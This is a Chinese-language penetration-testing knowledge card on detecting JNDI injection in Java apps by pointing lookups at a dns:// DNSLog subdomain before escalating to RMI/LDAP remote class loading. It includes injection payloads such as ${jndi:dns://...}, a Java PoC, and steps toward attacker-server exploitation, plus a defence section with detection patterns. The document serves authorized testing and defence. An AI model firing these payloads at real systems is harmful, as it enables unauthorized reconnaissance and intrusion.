---
id: web-java-deser-jndi-dns-protocol-lookup-probe
title: JNDI lookup 用 dns:// 协议做无服务器探测：DNSLog 确认注入点后再上 RMI/LDAP，避免暴露攻击服务器 IP
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-dns-protocol-lookup-oob-probe
aliases:
- JNDI DNS 探测
- dns:// dnslog
- JNDI 注入存在性验证
- DNSLog 探测 JNDI
- lookup dns 协议
- 无回显 JNDI 探测
tags:
- java
- jndi
- dns
- dnslog
- oob
- detection
- recon
cve: []
severity: low
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V753
  verified_at: '2026-11-14T12:37:40+08:00'
  notes: 已对照原文与23张图逐图核对：图20 代码 dns://192rzl.dnslog.cn 与 PortUnreachableException 栈（DnsClient.doUdpQuery/DnsClient.query）；图21 DNSLog 出现 192rzl.dnslog.cn 四条记录（来源为 27.40.26.x 递归解析器）；图23 InitialContext.lookup→getURLOrDefaultInitCtx→NamingManager.getURLContext(scheme) 与卡中原理一致；RMI/LDAP 复现图13/19（ReferenceWrapper、javaCodeBase、getObjectFactoryFromReference、弹计算器与 ClassCastException）已按 merge 并入既有低版本远程 codebase 卡，核对为同一利用链；与 pentest-recon-dnslog-log4j-mass-scan 等候选为不同入口/协议用法。原文版本表针对 RMI/LDAP 远程 codebase，本卡为 dns:// 探测技巧，未设 affected_versions。未验证点：未在本机执行 PoC、未访问文中 DNSLog 域名。
---

## 一句话结论

在怀疑某个参数被传入 `InitialContext.lookup()` 但还不能确认时，把参数值换成 `dns://<随机子域>.dnslog.cn` 并触发请求；JNDI 的 DNS provider 会向该域名发起 DNS 查询，DNSLog 平台记录到解析请求即证明 lookup 参数可控且目标可出网，确认后再换用 RMI/LDAP 远程类加载执行命令，从而避免在验证阶段就暴露自己的 RMI/LDAP 服务器 IP。

## 原理

- **JNDI 的 SPI 按 URL scheme 选择 provider**：`InitialContext.lookup(name)` 对带 scheme 的 URL 调 `NamingManager.getURLContext(scheme, ...)` 取对应 `Context`；`dns://host` 会进入 `com.sun.jndi.dns.DnsContext`，由 `DnsClient.query` 向解析器查询该主机名。
- **DNS 查询先于任何利用**：DNS provider 必须解析 `dns://` 后的主机名才能继续，因此受害者进程会向外发起 DNS 查询；即使域名没有 A 记录或后续查询抛 `PortUnreachableException`，查询本身已经到达 DNSLog 的权威/递归解析链路，平台会记录来源 IP 与时间。
- **为什么先探测**：直接使用 `rmi://`/`ldap://` 指向自己的服务器会在目标日志/流量中留下攻击者 IP，若漏洞并不存在则白暴露；DNSLog 只暴露一次 DNS 查询（来源通常是目标的出口解析器），能在几乎零成本、零暴露的情况下确认：
  - 参数确实进入了 JNDI lookup（而不是被过滤/转义）；
  - 目标允许出站 DNS；
  - 触发时机与请求对应。
- **局限**：DNS 可达不等于 TCP 可达（后续 RMI/LDAP 端口可能被防火墙拦截）；DNSLog 记录的可能是目标的递归解析器而非应用服务器 IP；`dns://` 无法证明远程 codebase 是否被信任（JDK 版本/`trustURLCodebase` 决定），因此它只是存在性探测，不是利用成功证明。
- **同协议变体**：用 `ldap://<子域>.dnslog.cn` 或 `rmi://<子域>.dnslog.cn` 时，客户端在建立连接前也会先解析主机名，DNSLog 同样能看到记录；Log4j2 等场景写成 `${jndi:dns://...}`/`${jndi:ldap://...}`。

## 触发条件

- 目标存在可控的 JNDI lookup 入口（直接 `lookup(userInput)`，或 Log4j2/Fastjson 等组件把输入带入 JNDI）。
- 目标应用允许出站 DNS 查询；测试方可使用 DNSLog 平台或自建权威 DNS。
- 目标 JDK 能解析 `dns://` scheme（JNDI DNS provider 默认存在）。
- 授权测试范围。

## 利用步骤

1. 在 DNSLog 平台获取唯一子域（如 `xxxx.dnslog.cn`）。
2. 把可疑参数值改为 `dns://xxxx.dnslog.cn`；若入口是 Log4j2 等日志注入，构造 `${jndi:dns://xxxx.dnslog.cn}`。
3. 触发目标执行 lookup（访问接口、登录、写日志等）。
4. 刷新 DNSLog 记录；出现解析记录即确认存在 JNDI 注入与出网 DNS。
5. 再换用 `ldap://`/`rmi://` 指向攻击者服务器，按版本选择远程 codebase 或本地工厂链继续利用；若需进一步隐蔽可继续用 DNSLog 验证 TCP 可达性。

## PoC

```java
// 漏洞端：lookup 参数可控
String url = "dns://xxxx.dnslog.cn";
new InitialContext().lookup(url);
// 只要 DNSLog 平台出现 xxxx.dnslog.cn 的解析记录，即证明 lookup 被触发
```

```text
# Log4j2 等日志注入入口的变体
${jndi:dns://xxxx.dnslog.cn}
```

## 变体与关联

- **确认后再利用**：低版本 RMI/LDAP 远程 codebase 类加载见 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]；高版本本地工厂绕过见该目录的 BeanFactory/c3p0/Tomcat ResourceFactory 等卡。
- **其他协议**：`ldap://`、`rmi://` 域名解析同样会在 DNSLog 留下记录；`dns://` 最直接，无需监听端口。
- **检测平台**：DNSLog.cn、ceye.io、自建权威 DNS；内网测试需确保目标使用可见的解析器。
- **边界**：DNS 探测成功只证明 lookup 可达；若目标为 JDK 高版本且未开启 trustURLCodebase，RMI/LDAP 远程类加载仍会失败，需要改用本地工厂链或反序列化通道。

## 检测与防御

- **服务端**：禁止把不可信输入传入 JNDI；对 lookup 的 scheme 与主机做白名单，拒绝 `dns://`、`ldap://`、`rmi://` 等外部地址；限制应用服务器的出站 DNS/TCP。
- **检测**：应用服务器向陌生域名发起 DNS 查询；日志/请求参数中出现 `${jndi:`、`dns://`、`ldap://`、`rmi://` 等特征；DNS 查询名包含随机子域（DNSLog 平台特征）；解析器日志中出现同一应用短时间内大量随机域名。
- **客户端加固的边界**：DNS 探测无需目标加载任何代码，只依赖 lookup 被触发，因此输入过滤必须落在 JNDI 调用前，而不是指望远程类加载限制。
